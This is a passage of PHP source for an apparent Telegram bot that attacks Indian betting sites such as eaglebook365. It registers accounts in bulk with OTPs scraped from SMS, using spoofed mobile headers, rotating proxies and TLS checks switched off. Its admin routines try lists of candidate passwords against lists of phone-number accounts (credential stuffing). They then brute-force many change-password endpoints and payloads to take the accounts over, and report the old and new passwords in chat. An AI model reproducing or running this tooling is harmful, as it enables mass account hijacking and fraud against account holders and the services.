        curl_multi_remove_handle($mh, $c); curl_close($c);
        $st = $res['result']['status'] ?? '';
        if (empty($res['ok']) || !in_array($st, ['member','administrator','creator'])) $ok = false;
    }
    curl_multi_close($mh); setVerified($uid, $ok); return $ok;
}

function sendJoinPrompt($chat_id) {
    $channels = getSettings()['channels'] ?? [];
    send_premium($chat_id, [
        ['❌', null], [" CHANNEL MEMBERSHIP REQUIRED!\n\n", null],
        ['📢', null], [" PEHLE CHANNEL JOIN KAREIN, PHIR CHECK PAR CLICK KAREIN.", null],
    ], forceJoinKeyboard($channels));
}

function extractOtp($body) {
    if (preg_match('/Your OTP is (\d{4,6})/i', $body, $m)) return $m[1];
    if (preg_match('/OTP[:\s]+(\d{4,6})/i', $body, $m)) return $m[1];
    if (preg_match('/\b(\d{4,6})\b.*(?:OTP|code|verify|otp)/i', $body, $m)) return $m[1];
    if (preg_match('/(?:OTP|code|verify|otp).*?\b(\d{4,6})\b/i', $body, $m)) return $m[1];
    return null;
}

function extractMessageText($msg) {
    if (!is_array($msg)) return '';
    foreach (['body', 'text', 'message', 'msg', 'SMS', 'sms', 'content'] as $field) {
        if (!empty($msg[$field]) && is_scalar($msg[$field])) {
            return (string)$msg[$field];
        }
    }
    return '';
}

function extractPhoneFromMsgs($msgs) {
    if (!is_array($msgs)) return null;
    $counts = [];
    foreach ($msgs as $msg) {
        if (!is_array($msg)) continue;
        $text = extractMessageText($msg);
        if ($text === '') continue;
        if (preg_match_all('/\b(?:\+91|91|0)?([6-9]\d{9})\b/', $text, $m)) {
            foreach ($m[1] as $p) $counts[$p] = ($counts[$p] ?? 0) + 1;
        }
    }
    if (empty($counts)) return null;
    arsort($counts);
    return (string)array_key_first($counts);
}

function cleanPhone($raw) {
    $d = preg_replace('/\D/', '', (string)$raw);
    if (strlen($d) == 12 && substr($d, 0, 2) == '91') $d = substr($d, 2);
    elseif (strlen($d) == 11 && substr($d, 0, 1) == '0') $d = substr($d, 1);
    if (strlen($d) > 10) $d = substr($d, -10);
    if (strlen($d) == 10 && in_array($d[0], ['6','7','8','9'])) return $d;
    return null;
}

function downloadTelegramFileContent($fileId) {
    $info = tg('getFile', ['file_id' => $fileId]);
    $filePath = $info['result']['file_path'] ?? '';
    if ($filePath === '') return null;

    $dlUrl = 'https://api.telegram.org/file/bot' . BOT_TOKEN . '/' . ltrim($filePath, '/');
    $ch = curl_init($dlUrl);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT => 30,
        CURLOPT_CONNECTTIMEOUT => 8,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $content = curl_exec($ch);
    $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    curl_close($ch);

    if ($code != 200 || $content === false || $content === '') return null;
    return (string)$content;
}

function browserHeaders($jsonBody = false, $bearerToken = null, $site = null) {
    $cfg = getSiteCfg($site);
    $ref = rtrim((string)$cfg['refer_url'], '/');
    $h = [
        'Accept: application/json, text/plain, */*',
        'Accept-Language: en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
        'Cache-Control: no-cache',
        'Pragma: no-cache',
        'User-Agent: Mozilla/5.0 (Linux; Android 13; SM-A5560) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        'sec-ch-ua: "Not-A.Brand";v="99", "Chromium";v="124"',
        'sec-ch-ua-mobile: ?1',
        'sec-ch-ua-platform: "Android"',
        'Origin: ' . $ref,
        'Referer: ' . $ref . '/',
    ];
    if ($jsonBody) {
        $h[] = 'Content-Type: application/json';
        if ($bearerToken !== null && trim((string)$bearerToken) !== '') {
            $tok = trim((string)$bearerToken);
            if (stripos($tok, 'Bearer ') !== 0) $tok = 'Bearer ' . $tok;
            $h[] = 'Authorization: ' . $tok;
        } else {
            $h[] = 'Authorization: Bearer null';
        }
    }
    return $h;
}

function multipartHeaders($bearerToken = null, $site = null) {
    $cfg = getSiteCfg($site);
    $ref = rtrim((string)$cfg['refer_url'], '/');
    $h = [
        'Accept: application/json, text/plain, */*',
        'Accept-Language: en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
        'Cache-Control: no-cache',
        'Pragma: no-cache',
        'User-Agent: Mozilla/5.0 (Linux; Android 13; SM-A5560) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
        'sec-ch-ua: "Not-A.Brand";v="99", "Chromium";v="124"',
        'sec-ch-ua-mobile: ?1',
        'sec-ch-ua-platform: "Android"',
        'Origin: ' . $ref,
        'Referer: ' . $ref . '/',
    ];
    if ($bearerToken !== null && trim((string)$bearerToken) !== '') {
        $tok = trim((string)$bearerToken);
        if (stripos($tok, 'Bearer ') !== 0) $tok = 'Bearer ' . $tok;
        $h[] = 'Authorization: ' . $tok;
    }
    return $h;
}

function buildSendOtpHandle($phone, $proxy = null, $otpType = 'registration', $site = null) {
    $cfg = getSiteCfg($site);
    $ch = curl_init($cfg['send_otp']);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode(['type' => (string)$otpType,'mobile' => (string)$phone,'countrycode' => '91']),
        CURLOPT_HTTPHEADER => browserHeaders(true, null, $cfg['key']),
        CURLOPT_TIMEOUT => 12, CURLOPT_CONNECTTIMEOUT => 6, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

function buildRegisterHandle($phone, $otp, $password, $proxy = null, $site = null) {
    $cfg = getSiteCfg($site);
    $ch = curl_init($cfg['register']);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode([
            'userid' => '', 'mobile' => (string)$phone, 'password' => (string)$password,
            'otp' => (int)$otp, 'isDownLine' => false, 'refer_code' => null, 'country_code' => '91', 'affiliate_code' => null,
        ]),
        CURLOPT_HTTPHEADER => browserHeaders(true, null, $cfg['key']),
        CURLOPT_TIMEOUT => 12, CURLOPT_CONNECTTIMEOUT => 6, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($ch, $proxy);
    return $ch;
}

/* ================= ADMIN EAGLEBOOK / SITE PASS CHANGE ================= */

function changeSingleAccountPasswordEaglebook($phone, $oldPassword, $newPassword, $proxy = null, $site = 'eaglebook365') {
    $cfg = getSiteCfg($site);
    $cookieJar = tempnam(sys_get_temp_dir(), 'ebpass_');
    $respHeaders = [];

    $loginPayloads = [
        [
            'userid' => (string)$phone,
            'type' => 'phone',
            'password' => (string)$oldPassword,
            'countrycode' => '91',
        ],
        [
            'mobile' => (string)$phone,
            'password' => (string)$oldPassword,
            'country_code' => '91',
        ],
    ];

    $loggedIn = false;
    $token = null;
    $lastLoginErr = 'LOGIN FAIL';

    foreach ($loginPayloads as $lPayload) {
        $chLogin = curl_init($cfg['user_login']);
        curl_setopt_array($chLogin, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode($lPayload),
            CURLOPT_HTTPHEADER => browserHeaders(true, null, $cfg['key']),
            CURLOPT_COOKIEJAR => $cookieJar,
            CURLOPT_COOKIEFILE => $cookieJar,
            CURLOPT_HEADERFUNCTION => function($curl, $headerLine) use (&$respHeaders) {
                $len = strlen($headerLine);
                $parts = explode(':', $headerLine, 2);
                if (count($parts) === 2) {
                    $respHeaders[strtolower(trim($parts[0]))] = trim($parts[1]);
                }
                return $len;
            },
            CURLOPT_TIMEOUT => 12,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($chLogin, $proxy);
        $rawLogin = curl_exec($chLogin);
        $codeLogin = (int)curl_getinfo($chLogin, CURLINFO_HTTP_CODE);
        $errLogin = curl_error($chLogin);
        curl_close($chLogin);

        if ($errLogin !== '') {
            $lastLoginErr = 'LOGIN NET ERR';
            continue;
        }

        $jsonLogin = ($rawLogin !== false && $rawLogin !== '') ? json_decode((string)$rawLogin, true) : null;
        $explicitFail = is_array($jsonLogin) && (
            (isset($jsonLogin['success']) && $jsonLogin['success'] === false) ||
            (isset($jsonLogin['status']) && in_array(strtolower((string)$jsonLogin['status']), ['false', 'error', 'fail', 'failed', '0'], true))
        );

        if ($codeLogin >= 200 && $codeLogin < 300 && !$explicitFail) {
            $loggedIn = true;
            $token = is_array($jsonLogin) ? findTokenRecursive($jsonLogin) : null;
            if (!$token) {
                foreach (['authorization', 'x-access-token', 'x-auth-token', 'token'] as $hk) {
                    if (!empty($respHeaders[$hk])) {
                        $token = preg_replace('/^Bearer\s+/i', '', $respHeaders[$hk]);
                        break;
                    }
                }
            }
            if (!$token && file_exists($cookieJar)) {
                $cookieTxt = (string)file_get_contents($cookieJar);
                if (preg_match('/(eyJ[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+)/', $cookieTxt, $m)) {
                    $token = $m[1];
                }
            }
            break;
        }

        $msg = is_array($jsonLogin) ? trim((string)($jsonLogin['message'] ?? $jsonLogin['msg'] ?? $jsonLogin['error'] ?? '')) : '';
        $lastLoginErr = $msg !== '' ? ('LOGIN:' . substr($msg, 0, 22)) : ('LOGIN:' . $codeLogin);
    }

    if (!$loggedIn) {
        @unlink($cookieJar);
        return ['ok' => false, 'used_pass' => $oldPassword, 'reason' => $lastLoginErr];
    }

    $chgUrl = $cfg['change_my_password'] ?? (rtrim((string)$cfg['base_api'], '/') . '/change-my-password');
    $formFields = [
        'current_password' => (string)$oldPassword,
        'password' => (string)$newPassword,
        'confirm_password' => (string)$newPassword,
    ];

    $chChg = curl_init($chgUrl);
    curl_setopt_array($chChg, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => $formFields,
        CURLOPT_HTTPHEADER => multipartHeaders($token, $cfg['key']),
        CURLOPT_COOKIEJAR => $cookieJar,
        CURLOPT_COOKIEFILE => $cookieJar,
        CURLOPT_TIMEOUT => 12,
        CURLOPT_CONNECTTIMEOUT => 6,
        CURLOPT_ENCODING => '',
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    applyProxyToCurl($chChg, $proxy);
    $rawChg = curl_exec($chChg);
    $codeChg = (int)curl_getinfo($chChg, CURLINFO_HTTP_CODE);
    $errChg = curl_error($chChg);
    curl_close($chChg);
    @unlink($cookieJar);

    if ($errChg !== '') {
        return ['ok' => false, 'used_pass' => $oldPassword, 'reason' => 'CHG NET ERR'];
    }

    $jsonChg = ($rawChg !== false && $rawChg !== '') ? json_decode((string)$rawChg, true) : null;
    $msgChg = is_array($jsonChg) ? trim((string)($jsonChg['message'] ?? $jsonChg['msg'] ?? $jsonChg['error'] ?? '')) : '';

    $explicitChgFail = is_array($jsonChg) && (
        (isset($jsonChg['success']) && $jsonChg['success'] === false) ||
        (isset($jsonChg['status']) && in_array(strtolower((string)$jsonChg['status']), ['false', 'error', 'fail', 'failed', '0'], true))
    );

    $chgOk = ($codeChg >= 200 && $codeChg < 300) && !$explicitChgFail && (
        !empty($jsonChg['success'])
        || (!empty($jsonChg['status']) && in_array(strtolower((string)$jsonChg['status']), ['success', 'ok', 'true', '1'], true))
        || (stripos($msgChg, 'password') !== false && stripos($msgChg, 'fail') === false && stripos($msgChg, 'invalid') === false && stripos($msgChg, 'incorrect') === false)
        || (stripos($msgChg, 'chang') !== false && stripos($msgChg, 'fail') === false)
        || (stripos($msgChg, 'updat') !== false && stripos($msgChg, 'fail') === false)
    );

    if ($chgOk) {
        return ['ok' => true, 'used_pass' => $oldPassword, 'reason' => ''];
    }

    $reason = $msgChg !== '' ? ($codeChg . ':' . substr($msgChg, 0, 22)) : ('CHG HTTP ' . $codeChg);
    return ['ok' => false, 'used_pass' => $oldPassword, 'reason' => $reason];
}

function handleAdminPassChangeStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    setState($uid, [
        'step' => 'awaiting_eb_pchange_ids',
        'site' => 'eaglebook365',
    ]);
    send_premium($chat_id, [
        ['🔴', null], [" EAGLEBOOK365 PASS CHANGE\n\n", null],
        ["JIN IDS KA PASSWORD CHANGE KARNA HAI UNKE NUMBERS BHEJEIN (TEXT YA .TXT FILE):", null],
    ], cancelKeyboard());
}

function handleAdminPassChangeIdsInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $phones = array_values(array_unique(extractPhonesFromBulkText($rawTextOrContent)));
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' NO VALID 10-DIGIT IDS FOUND. SEND TEXT OR .TXT FILE:', null]], cancelKeyboard());
        return;
    }
    $st = getState($uid) ?: [];
    setState($uid, [
        'step' => 'awaiting_eb_pchange_oldpass',
        'site' => $st['site'] ?? 'eaglebook365',
        'eb_pchange_phones' => $phones,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($phones) . " IDS\n\n", null],
        ['🔑', null], [" AB BULK OLD PASSWORDS BHEJEIN (TEXT YA .TXT FILE — AGAR EK SE LOGIN NA HO TO DUSRA TRY HOGA):", null],
    ], cancelKeyboard());
}

function handleAdminPassChangeOldPassInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $oldPasses = extractPasswordsFromBulkText($rawTextOrContent);
    if (empty($oldPasses)) {
        send_premium($chat_id, [['❌', null], [' OLD PASSWORD KHALI NAHI HO SAKTA. DUBARA BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $st = getState($uid) ?: [];
    setState($uid, [
        'step' => 'awaiting_eb_pchange_newpass',
        'site' => $st['site'] ?? 'eaglebook365',
        'eb_pchange_phones' => $st['eb_pchange_phones'] ?? [],
        'eb_pchange_old_passes' => $oldPasses,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($oldPasses) . " OLD PASSWORDS\n\n", null],
        ['🆕', null], [" AB NAYA PASSWORD BHEJEIN JO SET KARNA HAI:", null],
    ], cancelKeyboard());
}

function runAdminEaglebookPassChange($uid, $chat_id, $phones, $oldPasses, $newPassword, $site = 'eaglebook365') {
    if (!isAdmin($uid)) return;
    $siteKey = normalizeSiteKey($site ?? 'eaglebook365');
    clearState($uid);

    $newPass = trim((string)$newPassword);
    $total = count($phones);
    $usedProxies = [];
    $statusMsg = send_premium($chat_id, [
        ['🔴', null], [" EAGLEBOOK PASS CHANGE FOR $total IDS...\n\n", null],
        ['⏳', null], [" PROGRESS: 0/$total", null],
    ]);
    $statusMid = $statusMsg['result']['message_id'] ?? null;

    $rows = [];
    $okCount = 0;
    $failCount = 0;
    $lastEdit = 0.0;

    foreach ($phones as $idx => $phone) {
        $orderedOld = $oldPasses;
        if (isset($oldPasses[$idx]) && trim((string)$oldPasses[$idx]) !== '') {
            $first = trim((string)$oldPasses[$idx]);
            $orderedOld = array_values(array_unique(array_merge([$first], $oldPasses)));
        }

        $changed = false;
        $lastErr = 'LOGIN FAIL';
        $px = pickUnusedProxy($usedProxies, $idx);

        foreach ($orderedOld as $tryOld) {
            $res = changeSingleAccountPasswordEaglebook($phone, $tryOld, $newPass, $px, $siteKey);
            if (!empty($res['ok'])) {
                $changed = true;
                $okCount++;
                $rows[] = [
                    'phone' => $phone,
                    'ok' => true,
                    'label' => 'OLD:' . $tryOld . ' -> NEW:' . $newPass,
                ];
                break;
            }
            $lastErr = $res['reason'] ?: 'LOGIN FAIL';
        }

        if (!$changed) {
            $failCount++;
            $rows[] = [
                'phone' => $phone,
                'ok' => false,
                'label' => $lastErr . ' [' . count($orderedOld) . ' TRIED]',
            ];
        }

        $doneNow = $idx + 1;
        $now = microtime(true);
        if ($statusMid && (($now - $lastEdit) >= 1.5 || $doneNow === $total)) {
            $lastEdit = $now;
            edit_premium($chat_id, $statusMid, [
                ['🔴', null], [" EAGLEBOOK PASS CHANGE FOR $total IDS...\n\n", null],
                ['📊', null], [" PROGRESS: $doneNow/$total | DONE: $okCount | FAILED: $failCount", null],
            ]);
        }
    }

    if ($statusMid) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $statusMid]);
    }

    $chunks = array_chunk($rows, PAGE_SIZE);
    $totalChunks = count($chunks);
    foreach ($chunks as $cIdx => $chunkRows) {
        $parts = [
            ['🔴', null], [" PASS CHANGE RESULT (" . ($cIdx + 1) . "/{$totalChunks})\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['🌐', null], [" SITE: ", null], [strtoupper($siteKey), null, 'code'], ["\n", null],
            ['📊', null], [" TOTAL: $total | ", null],
            ['✅', null], [" DONE: $okCount | ", null],
            ['❌', null], [" FAILED: $failCount\n\n", null],
        ];
        foreach ($chunkRows as $r) {
            $parts[] = ['⭐', null];
            $parts[] = [" " . $r['phone'] . " ", null];
            if ($r['ok']) {
                $parts[] = ['✅', null];
                $parts[] = [" ", null];
                $parts[] = [$r['label'], null, 'code'];
                $parts[] = ["\n", null];
            } else {
                $parts[] = ['❌', null];
                $parts[] = [" " . $r['label'] . "\n", null];
            }
        }
        send_premium($chat_id, $parts, ($cIdx === $totalChunks - 1) ? mainMenuKeyboard($uid) : null);
    }
}

/* ================= ADMIN LOGIN -> CHANGE PASSWORD FLOW ================= */

function changeSingleAccountPasswordAfterLogin($phone, $oldPassword, $newPassword, $proxy = null, $site = null) {
    $cfg = getSiteCfg($site);
    $cookieJar = tempnam(sys_get_temp_dir(), 'fpcpass_');
    $respHeaders = [];

    $loginPayloads = [
        [
            'userid' => (string)$phone,
            'type' => 'phone',
            'password' => (string)$oldPassword,
            'countrycode' => '91',
        ],
        [
            'mobile' => (string)$phone,
            'password' => (string)$oldPassword,
            'country_code' => '91',
        ],
    ];

    $loggedIn = false;
    $token = null;
    $lastLoginErr = 'LOGIN FAIL';

    foreach ($loginPayloads as $lPayload) {
        $chLogin = curl_init($cfg['user_login']);
        curl_setopt_array($chLogin, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => json_encode($lPayload),
            CURLOPT_HTTPHEADER => browserHeaders(true, null, $cfg['key']),
            CURLOPT_COOKIEJAR => $cookieJar,
            CURLOPT_COOKIEFILE => $cookieJar,
            CURLOPT_HEADERFUNCTION => function($curl, $headerLine) use (&$respHeaders) {
                $len = strlen($headerLine);
                $parts = explode(':', $headerLine, 2);
                if (count($parts) === 2) {
                    $respHeaders[strtolower(trim($parts[0]))] = trim($parts[1]);
                }
                return $len;
            },
            CURLOPT_TIMEOUT => 12,
            CURLOPT_CONNECTTIMEOUT => 6,
            CURLOPT_ENCODING => '',
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($chLogin, $proxy);
        $rawLogin = curl_exec($chLogin);
        $codeLogin = (int)curl_getinfo($chLogin, CURLINFO_HTTP_CODE);
        $errLogin = curl_error($chLogin);
        curl_close($chLogin);

        if ($errLogin !== '') {
            $lastLoginErr = 'LOGIN NET ERR';
            continue;
        }

        $jsonLogin = ($rawLogin !== false && $rawLogin !== '') ? json_decode((string)$rawLogin, true) : null;
        $explicitFail = is_array($jsonLogin) && (
            (isset($jsonLogin['success']) && $jsonLogin['success'] === false) ||
            (isset($jsonLogin['status']) && in_array(strtolower((string)$jsonLogin['status']), ['false', 'error', 'fail', 'failed', '0'], true))
        );

        if ($codeLogin >= 200 && $codeLogin < 300 && !$explicitFail) {
            $loggedIn = true;
            $token = is_array($jsonLogin) ? findTokenRecursive($jsonLogin) : null;
            if (!$token) {
                foreach (['authorization', 'x-access-token', 'x-auth-token', 'token'] as $hk) {
                    if (!empty($respHeaders[$hk])) {
                        $token = preg_replace('/^Bearer\s+/i', '', $respHeaders[$hk]);
                        break;
                    }
                }
            }
            if (!$token && file_exists($cookieJar)) {
                $cookieTxt = (string)file_get_contents($cookieJar);
                if (preg_match('/(eyJ[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+\.[A-Za-z0-9\-_]+)/', $cookieTxt, $m)) {
                    $token = $m[1];
                }
            }
            break;
        }

        $msg = is_array($jsonLogin) ? trim((string)($jsonLogin['message'] ?? $jsonLogin['msg'] ?? $jsonLogin['error'] ?? '')) : '';
        $lastLoginErr = $msg !== '' ? ('LOGIN:' . substr($msg, 0, 22)) : ('LOGIN:' . $codeLogin);
    }

    if (!$loggedIn) {
        @unlink($cookieJar);
        return ['ok' => false, 'used_pass' => $oldPassword, 'reason' => $lastLoginErr];
    }

    $baseApi = rtrim((string)$cfg['base_api'], '/');
    $endpoints = array_values(array_unique(array_merge(
        $cfg['change_password_endpoints'] ?? [],
        [
            $baseApi . '/change-my-password',
            $baseApi . '/change-password',
            $baseApi . '/update-password',
            $baseApi . '/reset-password',
            $baseApi . '/user/change-password',
            $baseApi . '/user/update-password',
            $baseApi . '/profile/change-password',
            $baseApi . '/account/change-password',
        ]
    )));

    $payloads = [
        [
            'current_password' => (string)$oldPassword,
            'password' => (string)$newPassword,
            'confirm_password' => (string)$newPassword,
        ],
        [
            'userid' => (string)$phone,
            'mobile' => (string)$phone,
            'countrycode' => '91',
            'old_password' => (string)$oldPassword,
            'current_password' => (string)$oldPassword,
            'password' => (string)$newPassword,
            'new_password' => (string)$newPassword,
            'confirm_password' => (string)$newPassword,
        ],
        [
            'oldPassword' => (string)$oldPassword,
            'newPassword' => (string)$newPassword,
            'confirmPassword' => (string)$newPassword,
        ],
        [
            'currentPassword' => (string)$oldPassword,
            'newPassword' => (string)$newPassword,
        ],
        [
            'old_password' => (string)$oldPassword,
            'new_password' => (string)$newPassword,
        ],
    ];

    $methods = ['POST', 'PUT', 'PATCH'];
    $lastReason = 'NO MATCHING CHG API';

    foreach ($endpoints as $epUrl) {
        foreach ($methods as $method) {
            foreach ($payloads as $pl) {
                $chChg = curl_init($epUrl);
                curl_setopt_array($chChg, [
                    CURLOPT_RETURNTRANSFER => true,
                    CURLOPT_CUSTOMREQUEST => $method,
                    CURLOPT_POSTFIELDS => json_encode($pl),
                    CURLOPT_HTTPHEADER => browserHeaders(true, $token, $cfg['key']),
                    CURLOPT_COOKIEJAR => $cookieJar,
                    CURLOPT_COOKIEFILE => $cookieJar,
                    CURLOPT_TIMEOUT => 12,
                    CURLOPT_CONNECTTIMEOUT => 6,
                    CURLOPT_ENCODING => '',
                    CURLOPT_SSL_VERIFYPEER => false,
                ]);
                applyProxyToCurl($chChg, $proxy);
                $rawChg = curl_exec($chChg);
                $codeChg = (int)curl_getinfo($chChg, CURLINFO_HTTP_CODE);
                $errChg = curl_error($chChg);
                curl_close($chChg);

                if ($errChg !== '') {
                    $lastReason = 'CHG NET ERR';
                    continue;
                }

                $jsonChg = ($rawChg !== false && $rawChg !== '') ? json_decode((string)$rawChg, true) : null;
                $msgChg = is_array($jsonChg) ? trim((string)($jsonChg['message'] ?? $jsonChg['msg'] ?? $jsonChg['error'] ?? '')) : '';

                $explicitChgFail = is_array($jsonChg) && (
                    (isset($jsonChg['success']) && $jsonChg['success'] === false) ||
                    (isset($jsonChg['status']) && in_array(strtolower((string)$jsonChg['status']), ['false', 'error', 'fail', 'failed', '0'], true))
                );

                $chgOk = ($codeChg >= 200 && $codeChg < 300) && !$explicitChgFail && (
                    !empty($jsonChg['success'])
                    || (!empty($jsonChg['status']) && in_array(strtolower((string)$jsonChg['status']), ['success', 'ok', 'true', '1'], true))
                    || (stripos($msgChg, 'password') !== false && stripos($msgChg, 'fail') === false && stripos($msgChg, 'invalid') === false && stripos($msgChg, 'incorrect') === false)
                    || (stripos($msgChg, 'chang') !== false && stripos($msgChg, 'fail') === false)
                    || (stripos($msgChg, 'updat') !== false && stripos($msgChg, 'fail') === false)
                );

                if ($chgOk) {
                    @unlink($cookieJar);
                    return ['ok' => true, 'used_pass' => $oldPassword, 'reason' => ''];
                }

                if ($codeChg !== 404 && $codeChg !== 405) {
                    if ($msgChg !== '') {
                        $lastReason = $codeChg . ':' . substr($msgChg, 0, 22);
                    } elseif ($codeChg > 0) {
                        $lastReason = 'CHG HTTP ' . $codeChg;
                    }
                }
            }
        }
    }

    @unlink($cookieJar);
    return ['ok' => false, 'used_pass' => $oldPassword, 'reason' => $lastReason];
}

function handleAdminChangePassStart($uid, $chat_id) {
    if (!isAdmin($uid)) return;
    setState($uid, ['step' => 'awaiting_admin_chg_ids']);
    send_premium($chat_id, [
        ['🔑', null], [" ADMIN CHANGE PASS\n\n", null],
        ["JIN IDS KA PASSWORD CHANGE KARNA HAI UNKE NUMBERS BHEJEIN (TEXT YA .TXT FILE):", null],
    ], cancelKeyboard());
}

function handleAdminChangePassIdsInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $phones = array_values(array_unique(extractPhonesFromBulkText($rawTextOrContent)));
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' NO VALID 10-DIGIT IDS FOUND. SEND TEXT OR .TXT FILE:', null]], cancelKeyboard());
        return;
    }
    setState($uid, [
        'step' => 'awaiting_admin_chg_oldpass',
        'chg_phones' => $phones,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($phones) . " IDS\n\n", null],
        ['🔓', null], [" AB 5–10 BULK CURRENT PASSWORDS BHEJEIN (LINE BY LINE TEXT YA .TXT FILE — AGAR EK SE LOGIN NA HO TO DUSRE SE RETRY HOGA):", null],
    ], cancelKeyboard());
}

function handleAdminChangePassOldPassInput($uid, $chat_id, $rawTextOrContent) {
    if (!isAdmin($uid)) return;
    $oldPasses = extractPasswordsFromBulkText($rawTextOrContent);
    if (empty($oldPasses)) {
        send_premium($chat_id, [['❌', null], [' CURRENT PASSWORD KHALI NAHI HO SAKTA. DUBARA BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $st = getState($uid) ?: [];
    setState($uid, [
        'step' => 'awaiting_admin_chg_newpass',
        'chg_phones' => $st['chg_phones'] ?? [],
        'chg_old_passes' => $oldPasses,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" LOADED " . count($oldPasses) . " CURRENT PASSWORDS\n\n", null],
        ['🆕', null], [" AB NAYA PASSWORD BHEJEIN JO SET KARNA HAI:", null],
    ], cancelKeyboard());
}

function runAdminBulkChangePassword($uid, $chat_id, $phones, $oldPasses, $newPassword, $site = null) {
    if (!isAdmin($uid)) return;
    $siteKey = normalizeSiteKey($site ?? getUserSelectedSite($uid));
    clearState($uid);

    $newPass = trim((string)$newPassword);
    $total = count($phones);
    $usedProxies = [];
    $statusMsg = send_premium($chat_id, [
        ['🔑', null], [" LOGGING IN (MULTI-PASS RETRY) & CHANGING PASSWORD FOR $total IDS...\n\n", null],
        ['⏳', null], [" PROGRESS: 0/$total", null],
    ]);
    $statusMid = $statusMsg['result']['message_id'] ?? null;

    $rows = [];
    $okCount = 0;
    $failCount = 0;
    $lastEdit = 0.0;

    foreach ($phones as $idx => $phone) {
        $orderedOld = $oldPasses;
        if (isset($oldPasses[$idx]) && trim((string)$oldPasses[$idx]) !== '') {
            $first = trim((string)$oldPasses[$idx]);
            $orderedOld = array_values(array_unique(array_merge([$first], $oldPasses)));
        }

        $changed = false;
        $lastErr = 'LOGIN FAIL';
        $px = pickUnusedProxy($usedProxies, $idx);

        foreach ($orderedOld as $tryOld) {
            $res = changeSingleAccountPasswordAfterLogin($phone, $tryOld, $newPass, $px, $siteKey);
            if (!empty($res['ok'])) {
                $changed = true;
                $okCount++;
                $rows[] = [
                    'phone' => $phone,
                    'ok' => true,
                    'label' => 'OLD:' . $tryOld . ' -> NEW:' . $newPass,
                ];
                break;
            }
            $lastErr = $res['reason'] ?: 'LOGIN FAIL';
        }

        if (!$changed) {
            $failCount++;
            $rows[] = [
                'phone' => $phone,
                'ok' => false,
                'label' => $lastErr . ' [' . count($orderedOld) . ' TRIED]',
            ];
        }

        $doneNow = $idx + 1;
        $now = microtime(true);
        if ($statusMid && (($now - $lastEdit) >= 1.5 || $doneNow === $total)) {
            $lastEdit = $now;
            edit_premium($chat_id, $statusMid, [
                ['🔑', null], [" LOGGING IN (MULTI-PASS RETRY) & CHANGING PASSWORD FOR $total IDS...\n\n", null],
                ['📊', null], [" PROGRESS: $doneNow/$total | DONE: $okCount | FAILED: $failCount", null],
            ]);
        }
    }

    if ($statusMid) {
        @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $statusMid]);
    }

    $chunks = array_chunk($rows, PAGE_SIZE);
    $totalChunks = count($chunks);
    foreach ($chunks as $cIdx => $chunkRows) {
        $parts = [
            ['🔑', null], [" CHANGE PASS RESULT (" . ($cIdx + 1) . "/{$totalChunks})\n", null],
            ["━━━━━━━━━━━━━━━━━━\n", null],
            ['🌐', null], [" SITE: ", null], [strtoupper($siteKey), null, 'code'], ["\n", null],
            ['📊', null], [" TOTAL: $total | ", null],
            ['✅', null], [" DONE: $okCount | ", null],
            ['❌', null], [" FAILED: $failCount\n\n", null],
        ];
        foreach ($chunkRows as $r) {
            $parts[] = ['⭐', null];
            $parts[] = [" " . $r['phone'] . " ", null];
            if ($r['ok']) {
                $parts[] = ['✅', null];
                $parts[] = [" ", null];
                $parts[] = [$r['label'], null, 'code'];
                $parts[] = ["\n", null];
            } else {
                $parts[] = ['❌', null];
                $parts[] = [" " . $r['label'] . "\n", null];
            }
        }
        send_premium($chat_id, $parts, ($cIdx === $totalChunks - 1) ? mainMenuKeyboard($uid) : null);
    }
}

/* ================= OTP LOGIN + BALANCE SESSION HELPERS ================= */

function loginWithOtpSession($phone, $otp, $proxy = null, $site = null) {
    $cfg = getSiteCfg($site);
    $cookieJar = tempnam(sys_get_temp_dir(), 'fpcookie_');
    $respHeaders = [];
    $ch = curl_init($cfg['login_with_otp']);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
